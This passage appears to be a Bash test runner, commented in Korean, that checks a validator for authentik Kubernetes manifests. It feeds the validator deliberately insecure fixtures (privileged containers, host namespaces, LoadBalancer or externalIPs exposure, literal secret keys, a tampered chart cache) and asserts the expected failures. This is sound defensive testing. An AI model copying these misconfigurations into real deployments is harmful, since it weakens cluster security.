    k) command -v kustomize >/dev/null 2>&1 || set -- '+[SKIP] 15 AK — 도구 없음(kustomize)' ;;
    kh) { command -v kustomize >/dev/null 2>&1 && command -v helm >/dev/null 2>&1; } || set -- '+15 AK — 도구 없음' ;;
  esac
  run_case "$name" "$root" 1 --script "${AK_COPY[$combo]}" "$@"
}
AR='ak-render'
# (사본 장치) 원본 값 그대로인 사본이 준비를 지나는지 먼저 본다(P-42 — 트리는 ak-no-deploy와 같다 · 단계 표식에 닿지 않는다)
ak_case ak-copy-same "$AR/ak-no-deploy" same k "$AK_NONE" "$AK_NOF"
# ⓪ 기본 렌더 셋(단계 표식별 통과 꼴) · 렌더 · Deployment 판정
ak_case ak-ok-g1 "$AR/ak-ok-g1" g1 k "$AK_OK" '+객체 10 정확(ns identity · g1 · worker-only) · Ingress 0' "$AK_NOF"
ak_case ak-ok-g2 "$AR/ak-ok-g2" g2 k "$AK_OK" '+객체 11 정확(ns identity · g2 · worker-only) · Ingress 1' "$AK_NOF"   # + ingress.yaml(D4-4 그대로)
ak_case ak-ok-none "$AR/ak-ok-none" none k "$AK_OK" '+객체 9 정확(ns identity · g1 · none) · Ingress 0' "$AK_NOF"   # worker bootstrap env 셋 · ES authentik-bootstrap 삭제
ak_case ak-no-deploy "$AR/ak-no-deploy" g1 k "$AK_NONE" "$AK_NOF"   # Deployment 둘 삭제(부분 트리)
#   ak-deploy-dup: server Deployment 문서 하나 더(같은 이름 · ns monitoring — kustomize는 같은 (kind, ns, 이름)을 렌더하지 않는다: 「may not add resource with an
#     already registered id」 실측). 15.0은 이름으로 센다
ak_case ak-deploy-dup "$AR/ak-deploy-dup" g1 k "+[FAIL] 15.0 AK-render — $AK_L: Deployment authentik-server 2개 — 둘 이상" "$AK_NO"
ak_case ak-worker-missing "$AR/ak-worker-missing" g1 k "+[FAIL] 15.0 AK-render — $AK_L: Deployment authentik-worker 없음" "$AK_NO"
ak_case ak-helm-guard "$AR/ak-helm-guard" g1 kh '+[FAIL] 1 KUST — kustomize build 실패: platform/authentik' \
  '+[FAIL] 15.0 AK-render — platform/authentik 렌더 결과 없음' "$AK_NO"   # D4-1 + valuesInline 최상위 nodeSelector(n3 — 차트 가드)
ak_case ak-chart-pin "$AR/ak-chart-pin" pins kh "+[FAIL] 15.0 AK-render — platform/authentik/kustomization.yaml helmCharts 'authentik' 2026.8.7: 차트 tgz sha256" \
  "$AK_NO"   # D4-1–D4-3 그대로 · 사본의 AK_CHART_PINS = 다른 64 hex
ak_case ak-phase-bad "$AR/ak-ok-g1" bad k "+[FAIL] 15.0 AK-render — tests/validate.sh 단계 표식" "$AK_NO"   # (변이) 사본 AK_INGRESS_PHASE 'g3' — 표식 값 이상 fail-closed
ak_case ak-chart-pin-nover "$AR/ak-chart-pin" pinsnover kh \
  "+[FAIL] 15.0 AK-render — platform/authentik/kustomization.yaml helmCharts 'authentik' 2026.8.7: 차트 tgz 기록값 없음" "$AK_NO"   # (변이) 트리 = ak-chart-pin · 받기 전 FAIL
#   ⓪ 차트 캐시(계약 ⓪ 「검사 16 ⓪과 같은 규칙」 — T082 보정 2026-12-11 · fga-chart-cache-*와 같은 세 갈래). kustomize --enable-helm은
#     <디렉터리>/charts/<차트>-<판>/<차트>가 있으면 받지 않고 그 사본을 렌더한다. 트리 = tests/.tmp/ak-cache/<갈래>(원본 픽스처의 파일만 복사 — 렌더가
#     원본 픽스처 아래 남긴 charts/ 로컬 캐시는 옮기지 않는다) · 사본 조합 g1. ak_case의 트리 인자는 tests/fixtures 기준이라 ../.tmp/…로 넘긴다.
#     tracked: ak-chart-pin(D4-1–D4-3)을 렌더해 실제 차트를 풀고 Service 템플릿에 검사 15가 보지 않는 필드(sessionAffinity)를 더한 캐시를 사본 트리의
#       Git 인덱스에 넣는다 — 준비 단계에서 그 캐시로 렌더해 변조가 렌더에 실렸음을 먼저 확인한다(15.0은 받은 tgz만 대조해 이 캐시를 보지 못했다).
#     untracked: 같은 사본 트리를 Git 저장소로 두되 캐시는 추적하지 않는다(렌더가 만든 로컬 캐시 — 통과해야 한다 · 15.0 tgz 대조까지 돈다).
#     unreadable: Git 작업 트리 안에서 인덱스를 읽지 못하면(GIT_DIR이 없는 경로) 추적 여부를 모르므로 실패한다(트리 = ak-ok-g1 사본 — helm 0).
ak_cache_prep() { # <사본 루트> <tracked|untracked|unreadable> → 전역 AK_CACHE_ARGS(run_case 인자 — --env · 단언)
  local root=$1 mode=$2 src dir="$1/platform/authentik" cache rendered f
  AK_CACHE_ARGS=()
  if [[ $mode == unreadable ]]; then src="$FIX/$AR/ak-ok-g1/platform/authentik"; else src="$FIX/$AR/ak-chart-pin/platform/authentik"; fi
  mkdir -p "$dir" || return 1
  for f in "$src"/*; do
    if [[ -f $f ]]; then cp -- "$f" "$dir/" || return 1; fi
  done
  if [[ $mode == unreadable ]]; then
    AK_CACHE_ARGS=(--env "GIT_DIR=$root/no-such-git-dir" "+[FAIL] 15.0 AK-render — platform/authentik/charts: Git 인덱스를 읽을 수 없어" "$AK_NO")
    return 0
  fi
  git -C "$root" init -q || return 1
  # 도구가 없으면 ak_case가 「도구 없음」만 단언한다 — 캐시 준비를 건너뛴다.
  command -v kustomize >/dev/null 2>&1 && command -v helm >/dev/null 2>&1 || return 0
  kustomize build --enable-helm "$dir" > /dev/null || return 1
  cache="$dir/charts/authentik-2026.8.7/authentik"
  [[ -f $cache/templates/server/service.yaml ]] || return 1
  if [[ $mode == untracked ]]; then
    AK_CACHE_ARGS=("$AK_OK" "$AK_NOF" '+chart tgz = 기록값(2026.8.7 · sha256 6308b057c0c9…)')
    return 0
  fi
  awk '{ print } /^spec:/ && !done { print "  sessionAffinity: ClientIP"; done = 1 } END { if (!done) exit 1 }' \
    "$cache/templates/server/service.yaml" > "$cache/templates/server/service.yaml.new" || return 1
  mv -- "$cache/templates/server/service.yaml.new" "$cache/templates/server/service.yaml" || return 1
  rendered=$(kustomize build --enable-helm "$dir") || return 1
  [[ ${rendered//$'\r'/} == *$'\n  sessionAffinity: ClientIP\n'* ]] || return 1
  # 변조한 템플릿 하나만 인덱스에 넣는다 — 규칙은 「추적 파일 0」이라 하나면 충분하고, 캐시 전체는 Windows 경로 길이를 넘는다(fga-chart-cache-tracked와 같다).
  git -C "$root" -c core.autocrlf=false add -f -- platform/authentik/charts/authentik-2026.8.7/authentik/templates/server/service.yaml || return 1
  AK_CACHE_ARGS=("+[FAIL] 15.0 AK-render — platform/authentik/charts: Git 인덱스에 추적 파일이 있다" '-curl 종료 코드' "$AK_NO")
}
ak_cache_case() { # <사례> <tracked|untracked|unreadable> <도구 k|kh>
  local name=$1 mode=$2 need=$3
  local -a AK_CACHE_ARGS=()
  if ! any_selected "$name"; then skip_cases "$name"; return 0; fi
  if ! ak_cache_prep "$TMP/ak-cache/$mode" "$mode"; then fail_case "$name" '사본 트리(tests/.tmp/ak-cache)를 준비할 수 없음'; return 0; fi
  ak_case "$name" "../.tmp/ak-cache/$mode" g1 "$need" "${AK_CACHE_ARGS[@]}"
}
ak_cache_case ak-chart-cache-tracked tracked kh
ak_cache_case ak-chart-cache-untracked untracked kh
ak_cache_case ak-chart-cache-unreadable unreadable k
# ① Service
ak_case ak-svc-80 "$AR/ak-svc-80" g1 k "+[FAIL] 15.1 AK-svc — $AK_SVC: 포트 집합" "$AK_NO"   # http port 80(n5)
ak_case ak-svc-target "$AR/ak-svc-target" g1 k "+[FAIL] 15.1 AK-svc — $AK_SVC: 포트 집합" "$AK_NO"   # http targetPort 9001
ak_case ak-svc-lb "$AR/ak-svc-lb" g1 k "+[FAIL] 15.1 AK-svc — $AK_SVC: spec.type" "+[FAIL] 15.1 AK-svc — $AK_SVC: spec.externalIPs" "$AK_NO"   # va
ak_case ak-svc-nodeport "$AR/ak-svc-nodeport" g1 k "+[FAIL] 15.1 AK-svc — $AK_SVC: spec.type" "+[FAIL] 15.1 AK-svc — $AK_SVC: 포트 'http' nodePort" \
  "+[FAIL] 15.1 AK-svc — $AK_SVC: 포트 'https' nodePort" "$AK_NO"   # vh
ak_case ak-svc-lbfields "$AR/ak-svc-lbfields" g1 k "+[FAIL] 15.1 AK-svc — $AK_SVC: spec.loadBalancerIP" \
  "+[FAIL] 15.1 AK-svc — $AK_SVC: spec.loadBalancerSourceRanges" "+[FAIL] 15.1 AK-svc — $AK_SVC: spec.externalTrafficPolicy" \
  "-[FAIL] 15.1 AK-svc — $AK_SVC: spec.type" "$AK_NO"   # type ClusterIP 그대로
ak_case ak-svc-extra-port "$AR/ak-svc-extra-port" g1 k "+[FAIL] 15.1 AK-svc — $AK_SVC: 포트 집합" "$AK_NO"   # 셋째 포트 metrics 9300
ak_case ak-svc-metrics "$AR/ak-svc-metrics" g1 k "+[FAIL] 15.10 AK-objects — $AK_L Service/identity/authentik-server-metrics:" \
  "+[FAIL] 15.1 AK-svc — $AK_L Service/identity/authentik-server-metrics: spec.type" "$AK_NO"   # 차트 server.metrics.* 렌더(LoadBalancer · metrics 9300)
ak_case ak-addl-service "$AR/ak-addl-service" g1 k "+[FAIL] 15.10 AK-objects — $AK_L Service/identity/ak-extra:" \
  "+[FAIL] 15.1 AK-svc — $AK_L Service/identity/ak-extra: spec.type" "$AK_NO"   # additionalObjects Service LoadBalancer 9000
ak_case ak-addl-extip "$AR/ak-addl-extip" g1 k "+[FAIL] 15.10 AK-objects — $AK_L Service/identity/ak-intercept:" \
  "+[FAIL] 15.1 AK-svc — $AK_L Service/identity/ak-intercept: spec.externalIPs" "$AK_NO"   # ClusterIP + externalIPs 203.0.113.10 443 → 9000
ak_case ak-svc-missing "$AR/ak-svc-missing" g1 k "+[FAIL] 15.1 AK-svc — $AK_SVC: Service 0개" "$AK_NO"   # (변이) Service authentik-server 삭제
# ② SA · RBAC · automount
ak_case ak-rbac "$AR/ak-rbac" g1 k "+[FAIL] 15.2 AK-sa — $AK_L ServiceAccount/identity/authentik:" "+[FAIL] 15.2 AK-sa — $AK_L Role/identity/authentik:" \
  "+[FAIL] 15.2 AK-sa — $AK_L RoleBinding/identity/authentik:" "+[FAIL] 15.2 AK-sa — $AK_L ClusterRole/authentik-identity:" \
  "+[FAIL] 15.2 AK-sa — $AK_L ClusterRoleBinding/authentik-identity:" "+[FAIL] 15.10 AK-objects — $AK_L ClusterRole/authentik-identity:" "$AK_NO"   # n2 렌더의 다섯
ak_case ak-automount "$AR/ak-automount" g1 k "+[FAIL] 15.2 AK-sa — $AK_DS: automountServiceAccountToken" "$AK_NO"   # n1
ak_case ak-sa-name "$AR/ak-sa-name" g1 k "+[FAIL] 15.2 AK-sa — $AK_DW: serviceAccountName" "$AK_NO"   # worker serviceAccountName authentik
# ③ securityContext · host 이름공간 · 컨테이너 꼴 · 프로브 · lifecycle
ak_case ak-psa-pod-nonroot "$AR/ak-psa-pod-nonroot" g1 k "+[FAIL] 15.3 AK-psa — $AK_DS: 파드 securityContext.runAsNonRoot" "$AK_NO"
ak_case ak-psa-pod-seccomp "$AR/ak-psa-pod-seccomp" g1 k "+[FAIL] 15.3 AK-psa — $AK_DS: 파드 securityContext.seccompProfile.type" "$AK_NO"
ak_case ak-psa-ape "$AR/ak-psa-ape" g1 k "+[FAIL] 15.3 AK-psa — $AK_DW: 컨테이너 'worker' securityContext.allowPrivilegeEscalation" "$AK_NO"
ak_case ak-psa-drop "$AR/ak-psa-drop" g1 k "+[FAIL] 15.3 AK-psa — $AK_DW: 컨테이너 'worker' securityContext.capabilities.drop" "$AK_NO"
ak_case ak-psa-c-nonroot "$AR/ak-psa-c-nonroot" g1 k "+[FAIL] 15.3 AK-psa — $AK_DS: 컨테이너 'server' securityContext.runAsNonRoot" "$AK_NO"
ak_case ak-psa-c-seccomp "$AR/ak-psa-c-seccomp" g1 k "+[FAIL] 15.3 AK-psa — $AK_DW: 컨테이너 'worker' securityContext.seccompProfile.type" "$AK_NO"
ak_case ak-psa-priv "$AR/ak-psa-priv" g1 k "+[FAIL] 15.3 AK-psa — $AK_DS: 컨테이너 'server' securityContext.privileged" "$AK_NO"
ak_case ak-psa-capadd "$AR/ak-psa-capadd" g1 k "+[FAIL] 15.3 AK-psa — $AK_DS: 컨테이너 'server' securityContext.capabilities.add" "$AK_NO"   # NET_BIND_SERVICE
ak_case ak-psa-hostnet "$AR/ak-psa-hostnet" g1 k "+[FAIL] 15.3 AK-psa — $AK_DS: 파드 hostNetwork" "$AK_NO"
ak_case ak-psa-hostpid "$AR/ak-psa-hostpid" g1 k "+[FAIL] 15.3 AK-psa — $AK_DW: 파드 hostPID" "$AK_NO"
ak_case ak-psa-hostipc "$AR/ak-psa-hostipc" g1 k "+[FAIL] 15.3 AK-psa — $AK_DW: 파드 hostIPC" "$AK_NO"
ak_case ak-psa-hostport "$AR/ak-psa-hostport" g1 k "+[FAIL] 15.3 AK-psa — $AK_DS: 컨테이너 'server' 포트 'http' hostPort" "$AK_NO"   # hostPort 9000
ak_case ak-sidecar "$AR/ak-sidecar" g1 k "+[FAIL] 15.3 AK-psa — $AK_DS: 컨테이너 2개" "$AK_NO"   # 컨테이너 side(같은 이미지 · env · envFrom · securityContext · /etc/pg · sleep)
ak_case ak-init "$AR/ak-init" g1 k "+[FAIL] 15.3 AK-psa — $AK_DW: initContainers" "$AK_NO"   # initContainers init(같은 이미지 · env · envFrom · securityContext)
ak_case ak-probe-exec "$AR/ak-probe-exec" g1 k "+[FAIL] 15.3 AK-psa — $AK_DW: 컨테이너 'worker' 프로브 livenessProbe" "$AK_NO"   # exec [sh, -c, "true"]
ak_case ak-lifecycle "$AR/ak-lifecycle" g1 k "+[FAIL] 15.3 AK-psa — $AK_DW: 컨테이너 'worker' lifecycle" "$AK_NO"   # postStart exec [sh, -c, "true"]
ak_case ak-probe-missing "$AR/ak-probe-missing" g1 k "+[FAIL] 15.3 AK-psa — $AK_DW: 컨테이너 'worker' 프로브 readinessProbe 없음" "$AK_NO"   # (변이) worker readinessProbe 삭제
ak_case ak-probe-handler "$AR/ak-probe-handler" g1 k "+[FAIL] 15.3 AK-psa — $AK_DS: 컨테이너 'server' 프로브 livenessProbe 처리기" "$AK_NO"   # (변이) httpGet → tcpSocket
ak_case ak-probe-path "$AR/ak-probe-path" g1 k "+[FAIL] 15.3 AK-psa — $AK_DS: 컨테이너 'server' 프로브 readinessProbe httpGet" "$AK_NO"   # (변이) ready → live 경로
ak_case ak-container-name "$AR/ak-container-name" g1 k "+[FAIL] 15.3 AK-psa — $AK_DW: 컨테이너 'worker' 없음" "$AK_NO"   # (변이) 주 컨테이너 이름 worker → wk
ak_case ak-command "$AR/ak-command" g1 k "+[FAIL] 15.3 AK-psa — $AK_DS: 컨테이너 'server' command" "$AK_NO"   # (변이) 주 컨테이너 command [ak]
ak_case ak-args "$AR/ak-args" g1 k "+[FAIL] 15.3 AK-psa — $AK_DW: 컨테이너 'worker' args" "$AK_NO"   # (변이) args [worker] → [server]
ak_case ak-probe-http-scheme "$AR/ak-probe-http-scheme" g1 k "+[FAIL] 15.3 AK-psa — $AK_DS: 컨테이너 'server' 프로브 livenessProbe httpGet" \
  "$AK_NO"   # (하위 변이) httpGet + scheme HTTP — 키 = 정확히 {path, port}
ak_case ak-probe-port-num "$AR/ak-probe-port-num" g1 k "+[FAIL] 15.3 AK-psa — $AK_DS: 컨테이너 'server' 프로브 readinessProbe httpGet" \
  "$AK_NO"   # (하위 변이) port 이름 http → 번호 9000(같은 포트) — port = 이름 http
# ④ 비밀 — 차트 Secret · env secretKeyRef · envFrom · ConfigMap 키 · bootstrap 단계 · ES data
ak_case ak-secret-chart "$AR/ak-secret-chart" g1 k "+[FAIL] 15.4 AK-secret — $AK_SEC: 차트 Secret 키 'AUTHENTIK_SECRET_KEY'에 금지 낱말" "$AK_NO"   # n4(값 = 표식)
ak_case ak-secret-stringdata "$AR/ak-secret-stringdata" g1 k "+[FAIL] 15.4 AK-secret — $AK_SEC: stringData" "$AK_NO"   # stringData AUTHENTIK_LOG_LEVEL(비밀 아님)
ak_case ak-chart-key-extra "$AR/ak-chart-key-extra" g1 k "+[FAIL] 15.4 AK-secret — $AK_SEC: 차트 Secret 키 집합" "$AK_NO"   # + AUTHENTIK_LISTEN__TRUSTED_PROXY_CIDRS(값 = 표식)
ak_case ak-chart-keys-nover "$AR/ak-ok-g1" keys k "+[FAIL] 15.4 AK-secret — $AK_SEC: 차트 Secret 판 '2026.8.7'" "$AK_NO"   # 트리 = ak-ok-g1 · 사본 = 2026.8.6 행만
ak_case ak-secret-literal "$AR/ak-secret-literal" g1 k "+[FAIL] 15.4 AK-secret — $AK_DS: 컨테이너 'server' env 'AUTHENTIK_SECRET_KEY' 리터럴" \
  "+[FAIL] 15.4 AK-secret — $AK_DW: 컨테이너 'worker' env 'AUTHENTIK_SECRET_KEY' 리터럴" "$AK_NO"   # global.env 꼴 — 두 컨테이너(값 = 표식)
ak_case ak-secret-optional "$AR/ak-secret-optional" g1 k \
  "+[FAIL] 15.4 AK-secret — $AK_DW: 컨테이너 'worker' env 'AUTHENTIK_BOOTSTRAP_PASSWORD' secretKeyRef.optional" "$AK_NO"   # ve
ak_case ak-secret-ref-chart "$AR/ak-secret-ref-chart" g1 k \
  "+[FAIL] 15.4 AK-secret — $AK_DS: 컨테이너 'server' env 'AUTHENTIK_POSTGRESQL__PASSWORD' secretKeyRef 이름 'authentik'" \
  "+[FAIL] 15.4 AK-secret — $AK_DW: 컨테이너 'worker' env 'AUTHENTIK_POSTGRESQL__PASSWORD' secretKeyRef 이름 'authentik'" "$AK_NO"   # 차트 Secret을 가리킨다(두 컨테이너)
ak_case ak-secret-ref-missing "$AR/ak-secret-ref-missing" g1 k \
  "+[FAIL] 15.4 AK-secret — $AK_DS: 컨테이너 'server' env 'AUTHENTIK_SECRET_KEY' secretKeyRef 이름 'authentik-sk-missing'" \
  "+[FAIL] 15.4 AK-secret — $AK_DW: 컨테이너 'worker' env 'AUTHENTIK_SECRET_KEY' secretKeyRef 이름 'authentik-sk-missing'" "$AK_NO"   # 렌더 ES target에 없는 이름
ak_case ak-env-ref-swap "$AR/ak-env-ref-swap" g1 k "+[FAIL] 15.4 AK-secret — $AK_DW: 컨테이너 'worker' env 'AUTHENTIK_BOOTSTRAP_PASSWORD' 짝" \
  "-[FAIL] 15.4 AK-secret — $AK_DW: 컨테이너 'worker' env 'AUTHENTIK_BOOTSTRAP_PASSWORD' secretKeyRef 이름" "$AK_NO"   # → authentik-secret-key/secret_key(렌더에 있는 target)
ak_case ak-secret-dup "$AR/ak-secret-dup" g1 k \
  "+[FAIL] 15.4 AK-secret — $AK_DS: 컨테이너 'server' env 'AUTHENTIK_SECRET_KEY' secretKeyRef 2번 — 정확히 한 번" "$AK_NO"
ak_case ak-secret-absent "$AR/ak-secret-absent" g1 k \
  "+[FAIL] 15.4 AK-secret — $AK_DW: 컨테이너 'worker' env 'AUTHENTIK_POSTGRESQL__PASSWORD' secretKeyRef 없음" "$AK_NO"
ak_case ak-envfrom-bootstrap-server "$AR/ak-envfrom-bootstrap-server" g1 k "+[FAIL] 15.4 AK-secret — $AK_DS: 컨테이너 'server' envFrom" \
  "+[FAIL] 15.4 AK-secret — $AK_DS: bootstrap 단계 worker-only:" "$AK_NO"   # vb
ak_case ak-envfrom-cm "$AR/ak-envfrom-cm" g1 k "+[FAIL] 15.4 AK-secret — $AK_DS: 컨테이너 'server' envFrom" \
  "+[FAIL] 15.4 AK-secret — $AK_DW: 컨테이너 'worker' envFrom" "$AK_NO"   # vc — configMapRef ak-bp-core
ak_case ak-cm-denykey "$AR/ak-cm-denykey" g1 k "+[FAIL] 15.4 AK-secret — $AK_L ConfigMap/identity/ak-bp-core: data 키 'AUTHENTIK_SECRET_KEY'" "$AK_NO"   # 값 = 표식
ak_case ak-bootstrap-server "$AR/ak-bootstrap-server" g1 k "+[FAIL] 15.4 AK-secret — $AK_DS: bootstrap 단계 worker-only:" "$AK_NO" \
  "+[FAIL] 15.4 AK-secret — $AK_DS: bootstrap 단계 worker-only: 컨테이너 'server' AUTHENTIK_BOOTSTRAP_*"   # server env BOOTSTRAP_TOKEN · (변이) env 이름 자리 단언
ak_case ak-bootstrap-missing "$AR/ak-bootstrap-missing" g1 k \
  "+[FAIL] 15.4 AK-secret — $AK_DW: bootstrap 단계 worker-only: 컨테이너 'worker' AUTHENTIK_BOOTSTRAP_*" "$AK_NO"   # worker BOOTSTRAP_TOKEN 삭제
ak_case ak-bootstrap-pwhash "$AR/ak-bootstrap-pwhash" g1 k "+[FAIL] 15.4 AK-secret — $AK_DW: 컨테이너 'worker' env 'AUTHENTIK_BOOTSTRAP_PASSWORD_HASH' 리터럴" \
  "+[FAIL] 15.4 AK-secret — $AK_DW: bootstrap 단계 worker-only: 컨테이너 'worker' AUTHENTIK_BOOTSTRAP_*" "$AK_NO"   # vg(값 = 표식)
ak_case ak-bootstrap-vol "$AR/ak-bootstrap-vol" g1 k "+[FAIL] 15.4 AK-secret — $AK_DS: bootstrap 단계 worker-only:" \
  "+[FAIL] 15.13 AK-vol — $AK_DS: 볼륨" "$AK_NO"   # server 볼륨 secret authentik-bootstrap + 마운트
ak_case ak-addl-deploy "$AR/ak-addl-deploy" g1 k "+[FAIL] 15.10 AK-objects — $AK_L Deployment/identity/ak-extra:" \
  "+[FAIL] 15.4 AK-secret — $AK_L Deployment/identity/ak-extra: bootstrap 단계 worker-only:" "$AK_NO"   # additionalObjects(envFrom authentik-bootstrap)
ak_case ak-es-extra "$AR/ak-es-extra" g1 k "+[FAIL] 15.10 AK-objects — $AK_L ExternalSecret/identity/ak-bs-mirror:" \
  "+[FAIL] 15.4 AK-secret — $AK_L ExternalSecret/identity/ak-bs-mirror: ES data" "$AK_NO"   # 같은 디렉터리 ES(platform/authentik bootstrap_token)
ak_case ak-bootstrap-none-env "$AR/ak-ok-g1" none k "+[FAIL] 15.4 AK-secret — $AK_DW: bootstrap 단계 none:" "$AK_NO" \
  "+[FAIL] 15.4 AK-secret — $AK_DW: bootstrap 단계 none: Secret authentik-bootstrap 참조" \
  "+[FAIL] 15.4 AK-secret — $AK_DW: bootstrap 단계 none: 컨테이너 'worker' AUTHENTIK_BOOTSTRAP_*"   # 트리 = ak-ok-g1(bootstrap env 그대로) · (변이) 참조 · env 이름 자리 단언
ak_case ak-bootstrap-none-es "$AR/ak-bootstrap-none-es" none k "+[FAIL] 15.4 AK-secret — $AK_ESB: ES data" \
  "+[FAIL] 15.10 AK-objects — $AK_ESB:" "$AK_NO"   # worker bootstrap env 셋 삭제 · ES 그대로
ak_case ak-es-noprop "$AR/ak-es-noprop" g1 k "+[FAIL] 15.4 AK-secret — $AK_ESK: ES data" "$AK_NO"   # data[0].remoteRef.property 삭제
ak_case ak-es-gjson "$AR/ak-es-gjson" g1 k "+[FAIL] 15.4 AK-secret — $AK_ESK: ES data" "$AK_NO"   # property "@this"
ak_case ak-es-noprop-none "$AR/ak-es-noprop-none" none k "+[FAIL] 15.4 AK-secret — $AK_ESK: ES data" "$AK_NO"   # ak-ok-none + property 삭제
ak_case ak-es-target-manifest "$AR/ak-es-target-manifest" g1 k "+[FAIL] 15.4 AK-secret — $AK_ESB: ES data" "$AK_NO"   # spec.target.manifest ConfigMap
ak_case ak-es-orphan "$AR/ak-es-orphan" g1 k "+[FAIL] 15.4 AK-secret — $AK_ESB: ES data" "$AK_NO"   # creationPolicy Orphan
ak_case ak-chart-label "$AR/ak-chart-label" g1 k "+[FAIL] 15.4 AK-secret — $AK_SEC: 차트 Secret 판 —" "+[FAIL] 15.5 AK-image — $AK_DS: 라벨 helm.sh/chart" \
  "$AK_NO"   # (변이) server 라벨 helm.sh/chart 삭제
ak_case ak-secret-cmref "$AR/ak-secret-cmref" g1 k "+[FAIL] 15.4 AK-secret — $AK_DW: 컨테이너 'worker' env 'AUTHENTIK_BOOTSTRAP_TOKEN' valueFrom" \
  "$AK_NO"   # (변이) secretKeyRef → configMapKeyRef ak-bp-core
ak_case ak-env-ref-extra "$AR/ak-env-ref-extra" g1 k "+[FAIL] 15.4 AK-secret — $AK_DS: 컨테이너 'server' env 'AUTHENTIK_FOO_TOKEN' 짝" "$AK_NO"   # (변이) AK_ENV_REFS 밖 secretKeyRef env
ak_case ak-es-missing "$AR/ak-es-missing" g1 k "+[FAIL] 15.4 AK-secret — $AK_L ExternalSecret/identity/authentik-db-owner: ES data" \
  "+[FAIL] 15.10 AK-objects — $AK_L ExternalSecret/identity/authentik-db-owner: 없음" "$AK_NO"   # (변이) ES authentik-db-owner 삭제
ak_case ak-es-dup "$AR/ak-es-dup" g1 k "+[FAIL] 15.4 AK-secret — $AK_ESK: ES data — 같은 이름 2개" "$AK_NO"   # (변이) + ES authentik-secret-key 사본(ns monitoring)
ak_case ak-envfrom-prefix "$AR/ak-envfrom-prefix" g1 k "+[FAIL] 15.4 AK-secret — $AK_DS: 컨테이너 'server' envFrom" \
  "$AK_NO"   # (하위 변이) envFrom[0] + prefix X_ — 항목 키 = 정확히 {secretRef}
ak_case ak-cm-binary-denykey "$AR/ak-cm-binary-denykey" g1 k "+[FAIL] 15.4 AK-secret — $AK_L ConfigMap/identity/ak-bp-core: binaryData 키 'AUTHENTIK_TOKEN'" \
  "$AK_NO"   # (하위 변이) binaryData 키(값 = 저엔트로피 표식) — data · binaryData 둘 다
ak_case ak-es-datafrom "$AR/ak-es-datafrom" g1 k "+[FAIL] 15.4 AK-secret — $AK_ESK: ES data — dataFrom(" \
  "$AK_NO"   # (하위 변이) + dataFrom extract platform/monitoring/grafana(15.11 밖 키) — spec.dataFrom 0
ak_case ak-es-rr-version "$AR/ak-es-rr-version" g1 k "+[FAIL] 15.4 AK-secret — $AK_ESK: ES data — data[0].remoteRef 키" \
  "$AK_NO"   # (하위 변이) data[0].remoteRef + version "1" — 키 = 정확히 {key, property}
# ⑤ 이미지
ak_case ak-image-drift "$AR/ak-image-drift" g1 k "+[FAIL] 15.5 AK-image — $AK_DS: 컨테이너 'server' image" \
  "+[FAIL] 15.5 AK-image — $AK_DW: 컨테이너 'worker' image" "$AK_NO"   # 태그 2026.8.6(라벨 8.7)
ak_case ak-image-nodigest "$AR/ak-image-nodigest" g1 k "+[FAIL] 15.5 AK-image — $AK_DW: 컨테이너 'worker' image" "$AK_NO"
ak_case ak-image-repo "$AR/ak-image-repo" g1 k "+[FAIL] 15.5 AK-image — $AK_DS: 컨테이너 'server' image" "$AK_NO"   # docker.io/goauthentik/server
ak_case ak-image-digest-drift "$AR/ak-image-digest-drift" g1 k "+[FAIL] 15.5 AK-image — $AK_DS: 컨테이너 'server' image digest ≠ 기록값" \
  "+[FAIL] 15.5 AK-image — $AK_DW: 컨테이너 'worker' image digest ≠ 기록값" "$AK_NO"   # digest "0"×64(꼴은 맞다)
ak_case ak-label-mismatch "$AR/ak-label-mismatch" g1 k "+[FAIL] 15.5 AK-image — $AK_DW: 라벨 helm.sh/chart 판 '2026.8.6' ≠" \
  "+[FAIL] 15.5 AK-image — $AK_DW: 판 '2026.8.6' — AK_IMAGE_PINS" "$AK_NO"   # (변이) worker 라벨 authentik-2026.8.6(server는 8.7)
# ⑥ env · CA 마운트
ak_case ak-ssl-verifyca "$AR/ak-ssl-verifyca" g1 k "+[FAIL] 15.6 AK-env — $AK_DS: 컨테이너 'server' env 'AUTHENTIK_POSTGRESQL__SSLMODE'" \
  "+[FAIL] 15.6 AK-env — $AK_DW: 컨테이너 'worker' env 'AUTHENTIK_POSTGRESQL__SSLMODE'" "$AK_NO"   # verify-ca(global.env 꼴 — 두 컨테이너)
ak_case ak-ssl-dup "$AR/ak-ssl-dup" g1 k "+[FAIL] 15.6 AK-env — $AK_DS: 컨테이너 'server' env 'AUTHENTIK_POSTGRESQL__SSLMODE' 2번 — 중복" "$AK_NO"   # 둘째 disable
ak_case ak-ca-mount "$AR/ak-ca-mount" g1 k "+[FAIL] 15.6 AK-env — $AK_DS: 컨테이너 'server' 마운트 '/etc/pg'" "$AK_NO"
ak_case ak-ca-mount-rw "$AR/ak-ca-mount-rw" g1 k "+[FAIL] 15.6 AK-env — $AK_DW: 컨테이너 'worker' 마운트 '/etc/pg'" "$AK_NO"   # readOnly false
ak_case ak-discover "$AR/ak-discover" g1 k "+[FAIL] 15.6 AK-env — $AK_DS: 컨테이너 'server' env 'AUTHENTIK_OUTPOSTS__DISCOVER'" \
  "+[FAIL] 15.6 AK-env — $AK_DW: 컨테이너 'worker' env 'AUTHENTIK_OUTPOSTS__DISCOVER'" "$AK_NO"   # 삭제(global.env 꼴 — 두 컨테이너)
ak_case ak-connopts-env "$AR/ak-connopts-env" g1 k "+[FAIL] 15.6 AK-env — $AK_DS: 컨테이너 'server' env 'AUTHENTIK_POSTGRESQL__CONN_OPTIONS'" "$AK_NO"
ak_case ak-connopts-chart "$AR/ak-connopts-chart" g1 k "+[FAIL] 15.6 AK-env — $AK_SEC: 차트 Secret 키 'AUTHENTIK_POSTGRESQL__CONN_OPTIONS'" "$AK_NO"
ak_case ak-env-extra "$AR/ak-env-extra" g1 k "+[FAIL] 15.6 AK-env — $AK_DS: 컨테이너 'server' env 이름 집합" \
  "+[FAIL] 15.6 AK-env — $AK_DW: 컨테이너 'worker' env 이름 집합" "$AK_NO"   # + AUTHENTIK_LISTEN__TRUSTED_PROXY_CIDRS 0.0.0.0/0(두 컨테이너)
# ⑦ nodeSelector · ⑧ 어노테이션 · ⑨ 블루프린트 CM
ak_case ak-nodesel "$AR/ak-nodesel" g1 k "+[FAIL] 15.7 AK-node — $AK_DW: nodeSelector" "$AK_NO"
ak_case ak-nodesel-extra "$AR/ak-nodesel-extra" g1 k "+[FAIL] 15.7 AK-node — $AK_DS: nodeSelector" "$AK_NO"   # + kubernetes.io/arch
